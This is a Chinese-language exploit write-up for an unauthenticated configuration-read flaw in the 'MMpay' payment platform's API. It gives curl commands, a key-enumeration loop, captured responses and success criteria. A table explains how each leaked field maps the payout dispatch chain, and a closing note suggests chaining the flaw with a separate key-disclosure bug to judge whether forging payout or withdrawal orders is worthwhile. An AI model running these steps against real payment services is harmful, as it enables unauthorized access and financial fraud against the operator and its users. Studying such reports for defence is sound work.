# MMpay /v1/ConfigData/getData 未授权配置读取

## 1. 基本信息
- 入口：`GET https://<API_HOST>/v1/ConfigData/getData?id=<KEY>`
- 鉴权：无（不需要 Cookie / Authorization / sessionid / 签名）
- 返回结构：`{"code":0,"msg":"","data":{"Data":"<JSON 字符串>"}}`
- API 域名来源：前端 `https://<FRONT_HOST>/config.json` 中的 `api` 字段

## 2. 复现步骤

### 2.1 取 API 域
```bash
curl -sk 'https://<FRONT_HOST>/config.json' -H 'User-Agent: Mozilla/5.0'
```
典型返回：
```json
{"api":"https://<API_HOST>","ws":"wss://<API_HOST>/web...","upload":"https://file.<...>"}
```

### 2.2 读派单/风控配置
```bash
curl -sk -D - 'https://<API_HOST>/v1/ConfigData/getData?id=dispatchSettings'
```
实测返回（HTTP/2 200，554B）：
```json
{"code":0,"msg":"","data":{"Data":"{\"autoDispatchEnabled\":true,\"dispatchAcceptTimeout\":60,\"maxDispatchRounds\":99,\"maxConcurrentOrders\":5,\"dispatchRetryInterval\":1,\"dispatchAlarmRounds\":30,\"onlineFilterEnabled\":0,\"onlineActiveMinutes\":1,\"scoreAlpha\":1.5,\"minDispatchScore\":20,\"coldStartScore\":60,\"coldStartMinOrders\":10,\"coldStartBoostEvery\":10,\"fuseTimeoutCount\":100,\"fuseRejectCount\":100,\"fuseRejectedReviewCount\":10,\"fuseRecoverHours\":1,\"dailyAmountLimitEnabled\":1,\"minDispatchAmount\":0,\"maxDispatchAmount\":0}"}}
```

### 2.3 读系统设置
```bash
curl -sk -D - 'https://<API_HOST>/v1/ConfigData/getData?id=systemSettings'
```
实测返回（HTTP/2 200，431B，敏感原值已脱敏）：
```json
{"code":0,"msg":"","data":{"Data":"{\"emailVerifyEnabled\":1,\"jwtIpBindingEnabled\":0,\"loginPageSubtitle\":\"MMpay\",\"logo\":\"https://file.<...>/...jpg\",\"needReview\":0,\"payoutOrderAllocMode\":\"dispatch\",\"payoutStudioRoleId\":\"<ROLE_ID>\",\"singleMaximumLimit\":\"\",\"slide\":[],\"snatchOrderTimeout\":30,\"subtitle\":\"MMpay\",\"systemCost\":\"\",\"title\":\"MMpay\"}"}}
```

### 2.4 键名枚举
```bash
for id in dispatchSettings systemSettings riskSettings paymentSettings \
          channelSettings payoutSettings withdrawSettings riskControlSettings config; do
  printf '%-22s ' "$id"
  curl -sk --max-time 15 -o /tmp/cd.json -w '%{http_code} %{size_download}B ' \
    "https://<API_HOST>/v1/ConfigData/getData?id=$id"
  head -c 80 /tmp/cd.json; echo
done
```
实测：仅 `dispatchSettings`(554B)、`systemSettings`(431B) 有数据；其余键
`{"code":0,"msg":"","data":null}`（31B），说明是键不存在而非鉴权拦截。

## 3. 判据
- 成立：HTTP 200 + `code:0` + `data.Data` 是非空 JSON 字符串。
- 不成立：401/403、HTML 登录页、`code` 非 0 且 msg 提示未登录/无权限。
- `data:null` 只代表该配置键不存在，需换键名，不能据此判定"未授权失败"。

## 4. 配置字段的利用含义（还原出款链路）
| 字段 | 含义 |
|---|---|
| `payoutOrderAllocMode` | 出款单分配模式，`dispatch` 表示走派单（抢单）池 |
| `needReview` | 0=出款单无需人工审核，直接进派单/执行 |
| `payoutStudioRoleId` | 派单工作室角色标识，可用于判断后台角色体系 |
| `autoDispatchEnabled` | 自动派单总开关 |
| `dispatchAcceptTimeout` / `maxDispatchRounds` / `dispatchRetryInterval` | 接单超时、最多派单轮次、重试间隔 → 决定一单多久能落地 |
| `maxConcurrentOrders` | 单账号/单通道并发接单上限 |
| `onlineFilterEnabled` / `onlineActiveMinutes` | 是否只派给在线（活跃）工作室 |
| `minDispatchScore` / `coldStartScore` / `scoreAlpha` / `coldStart*` | 派单打分与冷启动加权，影响接单概率 |
| `fuseTimeoutCount` / `fuseRejectCount` / `fuseRejectedReviewCount` / `fuseRecoverHours` | 熔断阈值与恢复时间 |
| `dailyAmountLimitEnabled` / `minDispatchAmount` / `maxDispatchAmount` | 日限额开关与单笔金额区间（0/0 表示未设置阈值） |
| `snatchOrderTimeout` | 抢单超时（秒） |

## 5. 注意事项
- 本接口为只读 GET，无副作用；不要尝试用它做写入。
- 该未授权点与同产品的 `/v1/login/GetSecretKey`（口令加密密钥下发）是两个独立缺陷，
  可组合使用：先取配置判断 `needReview=0` 且 `payoutOrderAllocMode=dispatch`，
  再评估是否值得继续往"构造代付/提现单"推进。
- `data.Data` 是二次编码的 JSON 字符串，解析时需再 `json.loads` 一次。
- 客户/无关资产名已去除；响应中角色 id 等内部标识按敏感值脱敏处理。
